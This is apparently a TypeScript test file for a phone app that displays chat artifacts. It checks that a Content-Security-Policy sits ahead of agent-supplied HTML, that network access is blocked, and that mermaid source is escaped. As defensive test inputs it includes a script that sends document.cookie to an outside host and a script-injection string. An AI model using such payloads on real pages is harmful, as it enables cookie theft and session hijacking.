import {ARTIFACT_CSP, artifactDocument, artifactKindOf, artifactTitle, isArtifact, ARTIFACT_MAX_BYTES, MERMAID_SRC} from '../artifacts';

const info = (name: string, mime: string, kind: string | null = 'chat-artifact') => ({id: 'a1', name, mime, size: 100, kind});

describe('published artifacts on the phone', () => {
  it('knows an artifact version by its asset kind and type, and nothing else', () => {
    expect(artifactKindOf(info('Продажи.html', 'text/html'))).toBe('html');
    expect(artifactKindOf(info('chart.svg', 'image/svg+xml'))).toBe('svg');
    expect(artifactKindOf(info('Отчёт-v2.md', 'text/markdown'))).toBe('markdown');
    expect(artifactKindOf(info('flow.mmd', 'text/plain'))).toBe('mermaid');
    expect(artifactKindOf(info('page.html', 'text/html', 'chat-file'))).toBeNull();
    expect(artifactKindOf(info('page.html', 'text/html', null))).toBeNull();
    expect(artifactKindOf(info('data.bin', 'application/octet-stream'))).toBeNull();
    expect(isArtifact(info('Продажи.html', 'text/html'))).toBe(true);
  });

  it('titles a version by its file name without the extension and the -vN suffix', () => {
    expect(artifactTitle('Продажи по неделям-v3.html')).toBe('Продажи по неделям');
    expect(artifactTitle('flow.mmd')).toBe('flow');
  });

  it('takes pages up to the store cap of 2 MB', () => {
    expect(ARTIFACT_MAX_BYTES).toBe(2 * 1024 * 1024);
  });

  it('puts the CSP and the theme in front of an html page, in its head when it has one', () => {
    const full = artifactDocument('html', '<!doctype html><html><head><title>t</title></head><body>hi</body></html>', true);
    expect(full).toContain(`content="${ARTIFACT_CSP}"`);
    expect(full.indexOf('Content-Security-Policy')).toBeLessThan(full.indexOf('<title>'));
    expect(full.match(/<!doctype/giu)).toHaveLength(1);
    expect(full).toContain("data-theme','dark'");
    expect(full).toContain('--gora-bg:#101216');
    const light = artifactDocument('html', '<h1>x</h1>', false);
    expect(light).toMatch(/^<!doctype html><html><head>/u);
    expect(light).toContain('--gora-bg:#ffffff');
    expect(light).toContain('<body><h1>x</h1></body>');
  });

  it('puts the policy before anything of the agent, whatever its markup does', () => {
    const lead = '<!doctype html><html><head><meta http-equiv="Content-Security-Policy"';
    const cases = [
      "<script>fetch('https://x/?'+document.cookie)</script><head></head><body>hi</body>",     // a script that runs before <head>
      '<body><p>hi</p><head><title>t</title></head></body>',                                   // <head> inside the body
      '<html><!-- <head> --><body><script>var s="<head>"</script></body></html>',
      '<div>no head at all</div><script>1</script>',
    ];
    for (const content of cases) {
      const doc = artifactDocument('html', content, false);
      expect(doc.startsWith(lead)).toBe(true);
      expect(doc.indexOf('Content-Security-Policy')).toBe(doc.lastIndexOf('Content-Security-Policy'));
      expect(doc.indexOf('Content-Security-Policy')).toBeLessThan(doc.indexOf(content.slice(0, 12)));
      expect(doc.indexOf('</head><body>')).toBeLessThan(doc.indexOf(content.slice(0, 12)));    // the agent's bytes all sit in the body
    }
  });

  it('has no network but the library hosts', () => {
    expect(ARTIFACT_CSP).toContain("connect-src 'none'");
    expect(ARTIFACT_CSP).toContain("frame-src 'none'");
    expect(ARTIFACT_CSP).toContain('https://cdn.jsdelivr.net');
    expect(ARTIFACT_CSP).not.toMatch(/\*|http:/u);
  });

  it('draws an svg centred and a mermaid diagram through a pinned library with the source escaped', () => {
    expect(artifactDocument('svg', '<svg></svg>', false)).toContain('place-items:center');
    const diagram = artifactDocument('mermaid', 'graph TD; A-->B; B-->"</pre><script>x()</script>"', true);
    expect(diagram).toContain(MERMAID_SRC);
    expect(diagram).toContain("securityLevel:'strict'");
    expect(diagram).toContain('A--&gt;B');
    expect(diagram).not.toContain('</pre><script>x()');
    expect(MERMAID_SRC).toMatch(/@\d+\.\d+\.\d+/u);
  });
});
